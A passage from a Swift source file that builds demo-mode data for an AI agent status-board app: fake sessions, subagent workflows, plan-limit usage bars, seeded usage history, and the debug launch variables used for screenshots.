//
//  DemoData.swift
//  AgStatus
//
//  Believable fake sessions for demo mode, plus a tick() that walks them
//  through plausible status transitions so the board feels alive, and the
//  Focus listeners those sessions would see.
//

import Foundation

enum DemoData {

    /// The two machines the demo's Focus-enabled sessions run on: a "Mac"
    /// whose listener is connected, and a "MacBook" that went away five
    /// minutes ago — so both faces of the "Bring to front" control show.
    static let onlineMachine = Host.Machine(id: "9f2c1b7e4d3a8f0c5e6b2a1d9c8f7e6b", name: "Mac")
    static let offlineMachine = Host.Machine(id: "0c4e7a19b3d25f68e1a7c9d04b6f2e83", name: "MacBook")

    /// Five sessions that look like a real evening of agent work, one of them
    /// a workflow running subagents (`reviewSession`).
    ///
    /// Their token totals are sized to their ages — roughly what a session of
    /// that length actually spends — and span the formats the card has to
    /// render: hundreds of thousands, millions, and (data-pipeline) a session
    /// with NO total at all. That last one is not an oversight. The totals
    /// arrive on the hook's own 15-minute throttle, so a card younger than that
    /// legitimately has no figure yet, and the design gets reviewed here: the
    /// absent case has to be in front of the owner, showing no number rather
    /// than a zero or a dash.
    static func initialSessions() -> [Session] {
        #if DEBUG
        return agedForScreenshots(seededSessions())
        #else
        return seededSessions()
        #endif
    }

    private static func seededSessions() -> [Session] {
        #if DEBUG
        if usesPool { return scenarioSessions() }
        #endif
        let now = nowMillis()
        return [
            Session(id: "demo-api-server",
                    name: "api-server",
                    status: .coding,
                    message: "Editing src/auth/token.ts",
                    project: "acme-api",
                    createdAt: now - 42 * 60_000,
                    updatedAt: now - 15_000,
                    host: Host(machine: onlineMachine,
                               app: Host.App(slug: "agterm", name: "agterm", kind: "terminal")),
                    tokens: 486_200),
            reviewSession(now: now),
            // Finished eight minutes ago and nobody has looked: the card that
            // shows the closing beat when it finally moves.
            //
            // It deliberately reports no host. The beat sits in the same line
            // as the offline note and yields to it — a machine you cannot reach
            // is more actionable than how long something waited — so a card
            // with an offline machine can never display one. `data-pipeline`
            // has exactly that shape, which is why the beat needs a second card
            // to be visible at all here.
            Session(id: "demo-webapp",
                    name: "webapp",
                    status: .done,
                    message: "Finished — 12 files changed",
                    project: "acme-web",
                    createdAt: now - 95 * 60_000,
                    updatedAt: now - 8 * 60_000,
                    tokens: 1_438_000),
            // Eighteen minutes old and nothing reported for it yet: the card
            // that must show no number.
            Session(id: "demo-data-pipeline",
                    name: "data-pipeline",
                    status: .blocked,
                    message: "Needs permission approval",
                    project: "etl-jobs",
                    createdAt: now - 18 * 60_000,
                    updatedAt: now - 3 * 60_000,
                    host: Host(machine: offlineMachine,
                               app: Host.App(slug: "iterm2", name: "iTerm2", kind: "terminal"))),
            // A Codex session so the demo board shows both agents' limit
            // blocks, not just Claude's. Its total runs higher than a Claude
            // session of the same length because Codex counts cache reads in
            // its own cumulative figure — the two are not comparable, and the
            // demo should not imply they are.
            Session(id: "demo-docs-site",
                    name: "docs-site",
                    status: .done,
                    message: "All tasks complete — 12 files changed",
                    project: "docs",
                    source: "codex",
                    createdAt: now - 3 * 3_600_000,
                    updatedAt: now - 26 * 60_000,
                    tokens: 2_830_000),
        ]
    }

    /// Listener presence as the store keeps it: what a `machines` frame would
    /// seed, plus the offline `machine` frame the board saw five minutes ago.
    static func machines() -> [String: MachinePresence] {
        let now = nowMillis()
        let online = MachinePresence(id: onlineMachine.id, name: onlineMachine.name,
                                     online: true, since: now - 2 * 3_600_000)
        let offline = MachinePresence(id: offlineMachine.id, name: offlineMachine.name,
                                      online: false, lastSeen: now - 5 * 60_000)
        #if DEBUG
        if usesPool { return scenarioMachines([online, offline], now: now) }
        #endif
        return [online.id: online, offline.id: offline]
    }

    /// Plan-limit bars matching a busy-but-not-throttled evening: one block
    /// per agent, each with its own session, all-models and per-model windows.
    static func usage() -> [UsageInfo] {
        let now = nowMillis()
        var claudeWeek: Double = 62
        #if DEBUG
        // AGSTATUS_DEMO_LIMITS=hi puts Claude's weekly window past the 85%
        // where a limit is drawn in the blocked red. Since the heads gave the
        // alarm to the needs-you bar, red in a head can only be a limit, and
        // this is the capture that shows it.
        let limits = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_LIMITS"]
        if limits == "hi" { claudeWeek = 91 }
        var all = claudeAndCodex(now: now, claudeWeek: claudeWeek)
        if scenario == .threeLimits { all.append(geminiUsage(now: now)) }
        // AGSTATUS_DEMO_LIMITS=many gives Codex six windows, the most one
        // report may carry (MAX_USAGE_WINDOWS in src/store.ts): the head a
        // phone must not pin whole. A number, 1 to 6, gives it the first that
        // many, so either side of BoardArrangement.narrowPinnedWindows can be
        // captured.
        if let count = limits == "many" ? 6 : limits.flatMap(Int.init), (1...6).contains(count) {
            let six = codexSixWindows(now: now)
            let windows = Array(six.windows.prefix(count))
            all = all.map { $0.source == "codex" ? UsageInfo(source: "codex", windows: windows, updatedAt: now) : $0 }
        }
        return all
        #else
        return claudeAndCodex(now: now, claudeWeek: claudeWeek)
        #endif
    }

    #if DEBUG
    /// Codex at the six windows a report may carry: the all-models week, a
    /// session and a week for each of two models, and a code-review week.
    private static func codexSixWindows(now: Int64) -> UsageInfo {
        let week = now + 4 * 86_400_000 + 2 * 3_600_000
        return UsageInfo(source: "codex",
                         windows: [
                             UsageWindow(id: "week", label: "Weekly (all models)", usedPct: 47, resetsAt: week),
                             UsageWindow(id: "session_gpt_6_astra", label: "Session (GPT-6-Astra)",
                                         usedPct: 22, resetsAt: now + 96 * 60_000),
                             UsageWindow(id: "week_gpt_6_astra", label: "Weekly (GPT-6-Astra)",
                                         usedPct: 38, resetsAt: week),
                             UsageWindow(id: "session_gpt_6_mini", label: "Session (GPT-6-Mini)",
                                         usedPct: 9, resetsAt: now + 41 * 60_000),
                             UsageWindow(id: "week_gpt_6_mini", label: "Weekly (GPT-6-Mini)",
                                         usedPct: 64, resetsAt: week),
                             UsageWindow(id: "week_review", label: "Weekly (code review)",
                                         usedPct: 12, resetsAt: week),
                         ],
                         updatedAt: now)
    }

    /// AGSTATUS_DEMO_STALE=<minutes> — every working session (planning,
    /// coding, testing) last reported that long ago. Past
    /// `SessionCardView.staleAfter`, ten minutes, that is a stale card, which
    /// the demo never shows otherwise: its sessions are seconds to a few
    /// minutes old. Pair it with AGSTATUS_DEMO_FREEZE, or the first tick
    /// brings a session back to life.
    private static func agedForScreenshots(_ sessions: [Session]) -> [Session] {
        guard let minutes = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_STALE"].flatMap(Int.init),
              minutes > 0 else { return sessions }
        let at = nowMillis() - Int64(minutes) * 60_000
        return sessions.map { session in
            guard session.status.isActive else { return session }
            var aged = session
            aged.updatedAt = min(session.updatedAt, at)
            aged.createdAt = min(session.createdAt, aged.updatedAt)
            return aged
        }
    }
    #endif

    /// The plan limits the demo's heads draw.
    ///
    /// The reset times are counted in typed units. Written as integer literals
    /// multiplied out inside the one array literal, they took 240,000 solver
    /// scopes and 62 MB to type-check with the solver set up as in CI's Xcode
    /// 26.3 (Swift 6.2, its old performance hacks on): a quarter and an eighth
    /// of what it allows an expression before it gives up. Typed, the literal
    /// takes under 300 scopes. The values are the same.
    private static func claudeAndCodex(now: Int64, claudeWeek: Double) -> [UsageInfo] {
        let minute: Int64 = 60_000, hour: Int64 = 3_600_000, day: Int64 = 86_400_000
        return [
            UsageInfo(source: "claude",
                      windows: [
                          UsageWindow(id: "session",
                                      label: "Current session",
                                      usedPct: 34,
                                      resetsAt: now + 137 * minute),
                          UsageWindow(id: "week",
                                      label: "Weekly (all models)",
                                      usedPct: claudeWeek,
                                      resetsAt: now + 2 * day + 5 * hour),
                          UsageWindow(id: "week_fable",
                                      label: "Weekly (Fable)",
                                      usedPct: 41,
                                      resetsAt: now + 2 * day + 5 * hour),
                      ],
                      updatedAt: now),
            UsageInfo(source: "codex",
                      windows: [
                          UsageWindow(id: "week",
                                      label: "Weekly (all models)",
                                      usedPct: 47,
                                      resetsAt: now + 4 * day + 2 * hour),
                          UsageWindow(id: "session_gpt_6_astra",
                                      label: "Session (GPT-6-Astra)",
                                      usedPct: 22,
                                      resetsAt: now + 96 * minute),
                          UsageWindow(id: "week_gpt_6_astra",
                                      label: "Weekly (GPT-6-Astra)",
                                      usedPct: 38,
                                      resetsAt: now + 4 * day + 2 * hour),
                      ],
                      updatedAt: now),
        ]
    }

    /// Offline stand-in for `/api/usage/history`: a month of plausible token
    /// spend per project, with the plan-limit readings recorded over it. The
    /// limit series deliberately start partway through the range — a board only
    /// knows the limits it has actually seen — and each one lands on the same
    /// percentage the demo bars show, so the two screens agree. Seeded, so the
    /// demo (and its screenshots) look the same on every launch.
    static func usageHistory(days: Int = UsageHistory.defaultDays) -> UsageHistory {
        let grid = UsageHistory.dayRange(days)
        var rng = SeededGenerator(seed: 0x51E5_A6ED_D0C5)
        var series: [UsageHistorySeries] = []
        var projects: [UsageProjectDay] = []

        for plan in plansForScreenshots {
            for window in plan.windows {
                series.append(limitSeries(source: plan.source, window: window, grid: grid, rng: &rng))
            }
            for project in plan.projects {
                projects.append(contentsOf: tokenRows(source: plan.source,
                                                      project: project,
                                                      grid: grid,
                                                      rng: &rng))
            }
        }
        // Quiet days, applied to the UNION rather than per project.
        //
        // `tokenRows` already skips about one day in five, but it rolls
        // independently for every project — and a day counts as active if ANY
        // project spent. With several projects the gaps almost never line up,
        // so the union covered nearly every day and the demo streak read
        // "Platinum, 90 days active" on launch: the ladder maxed, no tier below
        // the top reachable, and the forgiveness rule never exercised in the
        // one place it can actually be looked at.
        //
        // These offsets are counted back from today and chosen rather than
        // rolled, so the demo board is the same every launch and shows a
        // specific, reviewable shape: three consecutive quiet days nineteen
        // back end the run, and two isolated ones inside it are forgiven. That
        // lands on nineteen days — Silver, partway to Gold — which is a state
        // with something to draw, unlike the top rung.
        let quietOffsets: Set<Int> = [3, 11, 19, 20, 21]
        let quietDays = Set(quietOffsets.compactMap { offset -> String? in
            let index = grid.count - 1 - offset
            return grid.indices.contains(index) ? grid[index] : nil
        })
        let spent = projects.filter { !quietDays.contains($0.day) }

        return UsageHistory(days: grid.count, history: series, projects: spent)
    }

    /// What each demo agent has been spending, and on what.
    private struct DemoPlan {
        let source: String
        /// One per limit window: its id, how far back the board first recorded
        /// it, where it stands today, and whether it accrues over a week.
        let windows: [(id: String, startsDaysAgo: Int, endPct: Double, weekly: Bool)]
        /// Projects and their share of this agent's daily spend.
        let projects: [(name: String, weight: Double)]
    }

    /// `demoPlans`, except that AGSTATUS_DEMO_LIMITS=many (or 1–6), which
    /// gives Codex's head that many windows, gives its usage history the same
    /// ones: the chart's six line patterns can only be looked at with six.
    /// AGSTATUS_DEMO_FIRST_DAY=all, or a comma-separated list of window ids,
    /// starts those windows' history today, with a single reading: the
    /// chart's marks can only be looked at on a board's first day.
    private static var plansForScreenshots: [DemoPlan] {
        #if DEBUG
        var plans = demoPlans
        let limits = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_LIMITS"]
        if let count = limits == "many" ? 6 : limits.flatMap(Int.init), (1...6).contains(count) {
            plans = plans.map { plan in
                guard plan.source == "codex" else { return plan }
                return DemoPlan(source: plan.source,
                                windows: Array(codexSixHistory.prefix(count)),
                                projects: plan.projects)
            }
        }
        if let firstDay = ProcessInfo.processInfo.environment["AGSTATUS_DEMO_FIRST_DAY"] {
            let ids = Set(firstDay.split(separator: ",").map(String.init))
            plans = plans.map { plan in
                DemoPlan(source: plan.source,
                         windows: plan.windows.map { window in
                             guard firstDay == "all" || ids.contains(window.id) else { return window }
                             return (id: window.id, startsDaysAgo: 1, endPct: window.endPct, weekly: window.weekly)
                         },
                         projects: plan.projects)
            }
        }
        return plans
        #else
        return demoPlans
        #endif
    }

    #if DEBUG
    /// `codexSixWindows`' windows as history, each ending on its head's value.
    private static let codexSixHistory: [(id: String, startsDaysAgo: Int, endPct: Double, weekly: Bool)] = [
        ("week", 16, 47, true),
        ("session_gpt_6_astra", 6, 22, false),
        ("week_gpt_6_astra", 16, 38, true),
        ("session_gpt_6_mini", 5, 9, false),
        ("week_gpt_6_mini", 12, 64, true),
        ("week_review", 9, 12, true),
    ]
    #endif

    private static let demoPlans: [DemoPlan] = [
        DemoPlan(source: "claude",
                 windows: [("session", 9, 34, false),
                           ("week", 22, 62, true),
                           ("week_fable", 22, 41, true)],
                 projects: [("acme-api", 1.0),
                            ("acme-web", 0.66),
                            ("etl-jobs", 0.31),
                            ("infra-scripts", 0.12)]),
        DemoPlan(source: "codex",
                 windows: [("week", 16, 47, true),
                           ("session_gpt_6_astra", 6, 22, false),
                           ("week_gpt_6_astra", 16, 38, true)],
                 projects: [("docs", 1.0), ("acme-web", 0.42)]),
    ]

    /// A step function: one reading per day, kept only when it changed.
    private static func limitSeries(source: String,
                                    window: (id: String, startsDaysAgo: Int, endPct: Double, weekly: Bool),
                                    grid: [String],
                                    rng: inout SeededGenerator) -> UsageHistorySeries {
        let first = max(0, grid.count - window.startsDaysAgo)
        let now = nowMillis()
        var value = Double.random(in: 4...12, using: &rng)
        var last: Double?
        var points: [UsageHistoryPoint] = []

        for index in first..<grid.count {
            if window.weekly {
                // Weekly caps saw-tooth: they climb all week, then reset.
                if (grid.count - 1 - index) % 7 == 6 {
                    value = Double.random(in: 2...9, using: &rng)
                } else {
                    value = min(96, value + Double.random(in: 3...13, using: &rng))
                }
            } else {
                // A session window is short-lived; each day stands on its own.
                value = Double.random(in: 6...58, using: &rng)
            }
            // Today's reading is the one the board's bars already show.
            let reading = (index == grid.count - 1 ? window.endPct : value).rounded()
            guard reading != last else { continue }
            last = reading
            let at = min(now, UsageHistory.dayStartMillis(grid[index]) + 18 * 3_600_000)
            points.append(UsageHistoryPoint(at: at, usedPct: reading))
        }
        return UsageHistorySeries(source: source, windowId: window.id, points: points)
    }

    /// Absolute per-day totals, with the quiet days a real month has.
    private static func tokenRows(source: String,
                                  project: (name: String, weight: Double),
                                  grid: [String],
                                  rng: inout SeededGenerator) -> [UsageProjectDay] {
        var rows: [UsageProjectDay] = []
        for (index, day) in grid.enumerated() {
            if Double.random(in: 0..<1, using: &rng) < 0.18 { continue } // a day off
            let ramp = 0.55 + 0.45 * Double(index) / Double(max(1, grid.count - 1))
            let jitter = Double.random(in: 0.45...1.45, using: &rng)
            let tokens = (26_000_000 * project.weight * ramp * jitter).rounded()
            rows.append(UsageProjectDay(source: source, project: project.name, day: day, tokens: tokens))
        }
        return rows
    }

    /// splitmix64 — a few lines of deterministic randomness, so the demo screen
    /// is the same every time without pulling in a dependency.
    private struct SeededGenerator: RandomNumberGenerator {
        private var state: UInt64

        init(seed: UInt64) { state = seed }

        mutating func next() -> UInt64 {
            state &+= 0x9E37_79B9_7F4A_7C15
            var z = state
            z = (z ^ (z >> 30)) &* 0xBF58_476D_1CE4_E5B9
            z = (z ^ (z >> 27)) &* 0x94D0_49BB_1331_11EB
            return z ^ (z >> 31)
        }
    }

    /// Advances a random subset of sessions (at least one) along plausible
    /// transitions, refreshing messages and updatedAt. An emptied demo board
    /// re-seeds itself so the demo never dead-ends — with whatever the launch
    /// seeded it with, which for the debug `empty` scenario is nothing.
    static func tick(_ sessions: [Session]) -> [Session] {
        #if DEBUG
        if isFrozen { return sessions }
        #endif
        guard !sessions.isEmpty else { return initialSessions() }
        let now = nowMillis()
        var updated = sessions
        var changedAny = false

        for index in updated.indices where Double.random(in: 0..<1) < 0.45 {
            updated[index] = advance(updated[index], at: now)
            changedAny = true
        }
        if !changedAny, let index = updated.indices.randomElement() {
            updated[index] = advance(updated[index], at: now)
        }
        return updated
    }

    #if DEBUG
    /// AGSTATUS_DEMO_SCRIPT's steps, in the order they are played.
    static let script = DemoScript.steps(ProcessInfo.processInfo.environment["AGSTATUS_DEMO_SCRIPT"] ?? "")

    /// What a script needs of the demo: the machine its new cards run on, and
    /// the subagents it gives a card that is working with none.
    static func scriptedCard(id: String, name: String, project: String, at now: Int64) -> Session {
        Session(id: id, name: name, status: .idle, message: "", project: project, homeProject: project,
                createdAt: now, updatedAt: now,
                host: Host(machine: onlineMachine, app: Host.App(slug: "agterm", name: "agterm", kind: "terminal")))
    }

    static let scriptedSubtasks = [
        reviewRow(n: 1, ("verify:hook", .testing, "Run the hook suite — 214 tests")),
        reviewRow(n: 2, ("verify:web", .coding, "Editing card.css")),
    ]
    #endif

    /// A believable timeline for a demo session, ending in its current state.
    static func history(for session: Session) -> [HistoryEvent] {
        #if DEBUG
        if let board = subtaskScenario, session.id == board.focus {
            return subtaskTimeline(for: session)
        }
        #endif
        // A full session's worth of steps: enough to fill the timeline on the
        // largest iPhone, and to show a blocked stretch resolving.
        let steps: [(AgentStatus, String, Int64)] = [
            (.idle, "Session started", 46),
            (.planning, "Reading the codebase…", 44),
            (.planning, "Drafting an implementation plan", 40),
            (.coding, "Editing src/auth/token.ts", 35),
            (.coding, "Implementing retry with backoff", 31),
            (.testing, "npm test — 41 passing, 2 failing", 26),
            (.coding, "Fixing null check in parser.js", 22),
            (.blocked, "Needs permission approval", 18),
            (.coding, "Refactoring api/routes.ts", 14),
            (.testing, "npm test — 42 passing, 1 pending", 9),
            (.coding, "Writing SessionStore.swift", 5),
        ]
        var events: [HistoryEvent] = []
        for (index, step) in steps.enumerated() {
            events.append(HistoryEvent(seq: Int64(index),
                                       status: step.0,
                                       message: step.1,
                                       at: session.updatedAt - step.2 * 60_000))
        }
        events.append(HistoryEvent(seq: Int64(steps.count),
                                   status: session.status,
                                   message: session.message,
                                   at: session.updatedAt))
        return events.reversed() // newest first, like the server
    }

    // MARK: The workflow session

    /// The one demo session that runs subagents.
    private static let reviewID = "demo-review"

    /// The workflow session's own line, which a waiting subagent's takes over.
    private static let reviewMessage = "Running the review-and-verify workflow"

    /// A workflow at full stretch — the prototype's ten subagents (`review`)
    /// with fifteen already done — so the board shows its rows and footer,
    /// and the session screen its list. Subagent rows are what 1.7.0 adds to
    /// the board, and this demo is what App Review sees, so they are on it
    /// from the first frame; the tick takes them through the rest of the turn
    /// (`advanceReview`). The Android demo seeds the same session, row for
    /// row.
    ///
    /// Numbered from 3, as two finished before these started, so a debug
    /// launch's AGSTATUS_OPEN_SUBTASK=9 is verify:hook, as Android's
    /// agstatus_open_subtask 9 is. Its last report is older than
    /// api-server's, so the board's newest card is the one it was before this
    /// session joined it, and AGSTATUS_OPEN_HISTORY=1 still opens api-server.
    /// Its total takes in its subagents' spend, which the hook counts under
    /// the parent's id.
    private static func reviewSession(now: Int64) -> Session {
        Session(id: reviewID,
                name: "Review and verify the subtasks branch",
                status: .planning,
                message: reviewMessage,
                project: "claude-status",
                homeProject: "claude-status",
                createdAt: now - 38 * 60_000,
                updatedAt: now - 20_000,
                tokens: 2_364_000,
                subtasks: Subtasks(items: review.enumerated().map { reviewRow(n: $0.offset + 3, $0.element) },
                                   done: 15))
    }

    /// The prototype's `REVIEW`: a review-and-verify workflow, ten at once.
    private static let review: [(label: String, state: SubtaskState, activity: String)] = [
        ("review:hook", .testing, "Run hook tests with --no-file-parallelism"),
        ("review:listener", .coding, "Editing listener.ts"),
        ("review:product", .planning, "Searching: SubagentStop payload fields"),
        ("review:server", .coding, "Editing store.ts"),
        ("review:ios", .coding, "Editing SessionCardView.swift"),
        ("review:android", .planning, "Reading developer.android.com"),
        ("verify:hook", .testing, "Run the hook suite — 214 tests"),
        ("verify:server", .testing, "npm test -- store"),
        ("verify:web", .coding, "Editing card.css"),
        ("verify:privacy", .planning, "Search payloads for prompt text"),
    ]

    /// What the workflow starts next, by the new subagent's ordinal.
    private static let reviewStarts: [(label: String, state: SubtaskState, activity: String)] = [
        ("verify:android", .testing, "Run ./gradlew lint"),
        ("verify:docs", .coding, "Editing docs.html"),
        ("map:limits", .planning, "Search for the webhook budget"),
        ("test:ios", .testing, "xcodebuild test -scheme AgStatus"),
        ("Draft the 1.7 release notes", .coding, "Writing v1.7.0.md"),
    ]

    /// How a waiting subagent's activity reads, before what it was doing.
    private static let approve = "Approve: "
    /// How a subagent fails, as the hook words it: "Failed: " and the first
    /// line of the error.
    private static let failures = ["Failed: API error (overloaded)", "Failed: Prompt is too long"]
    /// The most rows the workflow runs at once; from there it only finishes.
    private static let maxReviewRows = 12
    /// Failed rows stay listed until the turn is over; two at most keeps the
    /// demo plausible.
    private static let maxReviewFailed = 2
    /// The hook's Stop line, and so the parent's own once its turn is over.
    private static let turnFinished = "Turn finished"
    /// The server's line between the last subagent finishing and the parent
    /// reading the results: its report hold.
    private static let readingResults = "Reading subagent results"

    /// One step of the workflow session, as its hook and the server would
    /// report it. While the parent's turn runs, one subagent starts,
    /// finishes, fails, or blocks or is approved: the changes that move a
    /// row. A subagent also says what it is doing within its state, at most
    /// once a minute, but that is written in place and moves nothing, and the
    /// demo leaves it out.
    ///
    /// Now and then the parent's own turn ends with its subagents still at
    /// work, and the card reads WORKING until the last of them finishes. Then
    /// "Reading subagent results" while the parent reads them, then done, the
    /// tally gone with the turn, and in time a new prompt starts the workflow
    /// over. So the demo shows every state a card with subagents can be in —
    /// Android's demo, step for step and at the same odds.
    ///
    /// Where nothing would move on a real board — the turn over and no new
    /// prompt yet, or only rows waiting on you — no frame comes, and the card
    /// holds still, its time included, as `advance` holds a stopped agent.
    private static func advanceReview(_ session: Session, at now: Int64) -> Session {
        // The parent has read the results; its report turn ends with nothing left running.
        if session.message == readingResults { return turnOver(session, at: now) }
        // Done, the tally gone with the turn: in time, a new prompt.
        guard let subtasks = session.subtasks else {
            return Double.random(in: 0..<1) < 0.35 ? newPrompt(session, at: now) : session
        }
        var items = subtasks.items
        // Every subagent finished while the turn ran: the turn ends quietly.
        guard items.contains(where: { $0.state != .failed }) else { return turnOver(session, at: now) }

        var done = subtasks.done
        // With something live, turnEnded is exactly "the parent's turn is over".
        var ownEnded = subtasks.turnEnded
        let waiting = items.firstIndex { $0.state == .blocked }
        let working = items.indices.filter { items[$0].state.isWorking }
        let failed = items.filter { $0.state == .failed }.count
        let roll = Double.random(in: 0..<1)
        if let waiting, roll < 0.5 {
            // Approval comes before anything else blocks.
            let activity = items[waiting].activity
            items[waiting].state = .coding
            items[waiting].activity = activity.hasPrefix(approve) ? String(activity.dropFirst(approve.count)) : activity
        } else if working.isEmpty {
            // Only rows waiting on you, or failed ones: nothing moves until you answer.
            return session
        } else if waiting == nil && roll < 0.15 {
            let index = working[Int.random(in: working.indices)]
            items[index].state = .blocked
            items[index].activity = approve + items[index].activity
        } else if roll < 0.25 && failed < maxReviewFailed {
            // One of the two that have run longest, which the card usually
            // shows: the crossed circle is then seen on the board, not only
            // on the session screen.
            let index = working[Int.random(in: 0..<min(2, working.count))]
            items[index].state = .failed
            items[index].activity = failures[Int.random(in: failures.indices)]
        } else if !ownEnded && roll < 0.37 {
            // The parent's own turn ends, its subagents still at work.
            ownEnded = true
        } else if ownEnded || roll < 0.75 || items.count >= maxReviewRows {
            // Once the turn is over nothing new starts, so the work runs down.
            items.remove(at: working[Int.random(in: working.indices)])
            done += 1
        } else {
            let n = nextOrdinal(items: items, done: done)
            items.append(reviewRow(n: n, reviewStarts[n % reviewStarts.count]))
        }
        return reported(session, ownEnded: ownEnded, items: items, done: done, at: now)
    }

    /// The workflow session as the server reports it, from the parent's own
    /// reading and its rows: a waiting subagent's approval first; then, once
    /// the parent's turn is over, the busiest subagent's state and "N
    /// subagents still running" (`derived`, the server's rule); then, every
    /// one finished, "Reading subagent results" until the parent is back;
    /// otherwise the parent's own line. Its total climbs while anything in it
    /// works, as `advance` has a working card's do.
    private static func reported(_ session: Session, ownEnded: Bool, items: [Subtask], done: Int,
                                 at now: Int64) -> Session {
        let live = items.contains { $0.state != .failed }
        let reading: (status: AgentStatus, message: String)
        if ownEnded && !live {
            reading = (.planning, readingResults)
        } else {
            reading = derived(own: ownEnded ? (.done, turnFinished) : (.planning, reviewMessage), items: items)
        }
        var next = session
        next.status = reading.status
        next.message = reading.message
        next.subtasks = items.isEmpty && done == 0
            ? nil
            : Subtasks(items: items, done: done, turnEnded: ownEnded && live)
        next.updatedAt = now
        next.tokens = spend(session.tokens, working: reading.status.isActive || (next.subtasks?.running ?? 0) > 0)
        return next
    }

    /// The turn fully over: the parent's own line, and the tally and failed
    /// rows gone with the turn.
    private static func turnOver(_ session: Session, at now: Int64) -> Session {
        var next = session
        next.status = .done
        next.message = turnFinished
        next.subtasks = nil
        next.updatedAt = now
        return next
    }

    /// A new prompt: the workflow starts over, numbered from 1, nothing done yet.
    private static func newPrompt(_ session: Session, at now: Int64) -> Session {
        let items = review.enumerated().map { reviewRow(n: $0.offset + 1, $0.element) }
        return reported(session, ownEnded: false, items: items, done: 0, at: now)
    }

    private static func reviewRow(n: Int, _ row: (label: String, state: SubtaskState, activity: String)) -> Subtask {
        Subtask(id: "demo-agent-\(n)", n: n, label: row.label, state: row.state, activity: row.activity)
    }

    /// The server's reading of a card with subagents (spec §4.5): a blocked
    /// one turns the card blocked unless the parent is itself; after the
    /// turn, the busiest state and "N subagents still running"; otherwise the
    /// parent's own. The demo has no server, so it has to say this itself.
    static func derived(own: (status: AgentStatus, message: String),
                        items: [Subtask]) -> (status: AgentStatus, message: String) {
        let live = items.filter { $0.state != .failed }
        let blocked = live.filter { $0.state == .blocked }
        let working = live.filter(\.state.isWorking)
        if own.status != .blocked, let first = blocked.first {
            return (.blocked, "Needs approval: \(first.label)" + (blocked.count > 1 ? " +\(blocked.count - 1)" : ""))
        }
        if own.status == .done || own.status == .idle, !working.isEmpty {
            let busiest: AgentStatus = working.contains { $0.state == .testing } ? .testing
                : working.contains { $0.state == .coding } ? .coding : .planning
            let count = working.count
            return (busiest, "\(count) subagent\(count == 1 ? "" : "s") still running")
        }
        return own
    }

    /// The ordinal a tick gives the subagent it starts: one past every
    /// subagent this turn has started, the finished ones included, as the
    /// server's `nextN` is — so never the number of one that has just
    /// finished. Taken from the rows on show alone, Subagent 6 finishing
    /// handed its "Subagent 6", and its id, to the next one to start. A start
    /// adds one to `done + items.count` and a finish moves one across it, so
    /// the sum only climbs.
    private static func nextOrdinal(items: [Subtask], done: Int) -> Int {
        max(items.map(\.n).max() ?? 0, done + items.count) + 1
    }

    // MARK: Scenarios

    #if DEBUG
    /// The boards the per-agent layout was designed against, by name.
    ///
    /// `docs/design/prototypes/agent-sections.html` is the agreed design, and
    /// it draws seven boards: the demo, and six that each put a different
    /// strain on the layout. AGSTATUS_DEMO_SCENARIO=<name> starts demo mode on
    /// the same one — the same sessions, card for card, from the same pool —
    /// so a simulator capture can be laid beside the prototype's and differ
    /// only where the implementation does.
    ///
    /// Debug builds only, like every other launch variable here. `demo` is the
    /// default and is the App Store demo board, untouched.
    ///
    /// The subagent boards come from the 1.7 design instead,
    /// `docs/design/prototypes/subtasks.html`: its `BASE` board around one
    /// card, and that card in each of its `SCENARIOS` — the same subagents,
    /// row for row, in the same order and with the same counts.
    ///
    /// The project boards come from the mockups of the board grouped by
    /// project (docs/design/project-sections.md): `projects` is the board its
    /// phone, iPad and web frames draw, card for card, and the other three
    /// each put one strain on it — a dozen sections, sessions that have moved,
    /// and sessions with no folder at all.
    ///
    /// The kanban boards are for the iPad's columns
    /// (docs/design/ipad-kanban.md): `kanban` is the busy board it was drawn
    /// with, card for card, and `kanban-fifty` is as many cards as a hosted
    /// board holds. Any device can draw them; one that has no kanban draws
    /// them as sections.
    ///
    /// The launch variables that go with it, all read only in a debug build:
    ///   AGSTATUS_DEMO           1 (SessionStore: starts in demo mode, on the
    ///                           board AGSTATUS_DEMO_SCENARIO names, after
    ///                           the verify() checks, which stop the app at
    ///                           launch if one fails)
    ///   AGSTATUS_BOARD_URL      <board URL> (SessionStore: adopts that board
    ///                           as pairing does, which saves it, and streams
    ///                           it; read before AGSTATUS_DEMO. A local
    ///                           server's http://127.0.0.1:<port> gives the
    ///                           simulator a real stream)
    ///   AGSTATUS_DEMO_SCENARIO  demo | busy | lopsided | solo | three |
    ///                           three-limits | long | empty, a project
    ///                           board: projects | manyprojects | moved |
    ///                           noproject, a kanban board: kanban |
    ///                           kanban-fifty, or a subagent board: subtasks |
    ///                           subtasks-ten | subtasks-thirty |
    ///                           subtasks-blocked | subtasks-failed |
    ///                           subtasks-finished | subtasks-background |
    ///                           subtasks-nested | subtasks-minimal |
    ///                           subtasks-codex | subtasks-long
    ///   AGSTATUS_DEMO_BLOCKED   claude (the first agent's blocked sessions
    ///                           are working instead) | none (nobody is
    ///                           blocked) | <n> (the first n blocked
    ///                           sessions stay blocked, the rest work)
    ///   AGSTATUS_DEMO_BLOCK     <id>[,<id>…] (those cards of a scenario
    ///                           are blocked as well, whatever it seeds them
    ///                           as: the bar naming a card it otherwise never
    ///                           would, such as projects' acme-api; on a
    ///                           subagent board, any card but the one with
    ///                           the subagents)
    ///   AGSTATUS_DEMO_MOVE      <id>:<folder>[,…] (a second and a half
    ///                           after launch, those cards' first real folder
    ///                           arrives, as a 1.7 server pins it: the one
    ///                           move a card makes between sections, out of
    ///                           No project, after the board has drawn it
    ///                           there)
    ///   AGSTATUS_DEMO_LIMITS    hi (Claude's weekly limit at 91%) | many
    ///                           (Codex reports six windows, and its usage
    ///                           history has six lines) | 1…6 (that many of
    ///                           the six)
    ///   AGSTATUS_DEMO_FIRST_DAY all | <window ids, comma-separated> (those
    ///                           windows' usage history starts today, with a
    ///                           single reading, as on a board's first day)
    ///   AGSTATUS_DEMO_STALE     <minutes> (every working session last
    ///                           reported that long ago: past 10, stale)
    ///   AGSTATUS_DEMO_TITLES    1 (Claude's cards carry session titles, as
    ///                           the Claude app names them, with the folder
    ///                           as the "in <repo>" — any scenario)
    ///   AGSTATUS_DEMO_FREEZE    1 (the demo stops ticking, so a capture
    ///                           cannot race a status change)
    ///   AGSTATUS_DEMO_SCRIPT    <ms> [list] <change> [& <change>]…
    ///                           [; <ms> …]… (changes to the board, each step
    ///                           that many milliseconds after the demo
    ///                           begins, at launch. It runs whether or not
